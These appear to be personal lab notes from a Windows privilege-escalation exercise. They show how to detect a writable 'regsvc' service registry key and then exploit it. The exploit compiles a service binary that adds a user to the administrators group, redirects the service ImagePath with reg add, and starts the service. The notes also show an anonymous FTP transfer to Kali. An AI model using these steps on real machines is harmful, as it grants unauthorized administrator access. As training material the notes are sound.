
### Detection

Windows VM

1. powershell -ep bypass
2. Open powershell prompt and type: Get-Acl -Path hklm:\System\CurrentControlSet\services\regsvc | fl
3. Notice that the output suggests that user belong to “NT AUTHORITY\INTERACTIVE” has “FullControl” permission over the registry key.
4. ![[Pasted image 20250505000507.png]]

### Exploitation

To take a file from windows to local kali machine we can use following
- on kali
- pip3 install pyftpdlib
- python -m pyftpdlib -p 21 --write
- on windows
- go to that folder and open terminal there
- ftp kali ip
- anonymous:anonymous login
- put filename

Windows VM

1. Copy ‘C:\Users\User\Desktop\Tools\Source\windows_service.c’ to the Kali VM.

Kali VM

1. Open windows_service.c in a text editor and replace the command used by the system() function to: cmd.exe /k net localgroup administrators user /add
2. Exit the text editor and compile the file by typing the following in the command prompt: x86_64-w64-mingw32-gcc windows_service.c -o x.exe 
3. (NOTE: if this is not installed, use 'sudo apt install gcc-mingw-w64') 
4. Copy the generated file x.exe, to the Windows VM.

Windows VM

1. Place x.exe in ‘C:\Temp’.
2. Open command prompt at type: reg add HKLM\SYSTEM\CurrentControlSet\services\regsvc /v ImagePath /t REG_EXPAND_SZ /d c:\temp\x.exe /f
3. /v indicates the value name that needs to be added to the registry service. Here ImagePath holds the path to the service file.
4. /t is the type. REG_EXPAND_SZ is saying we are going to run a string which is following.
5. /d is the data
6. /f is that we dont want any prompt means we dont any confirmation just run it
7. In the command prompt type: sc start regsvc
8. It is possible to confirm that the user was added to the local administrators group by typing the following in the command prompt: net localgroup administrators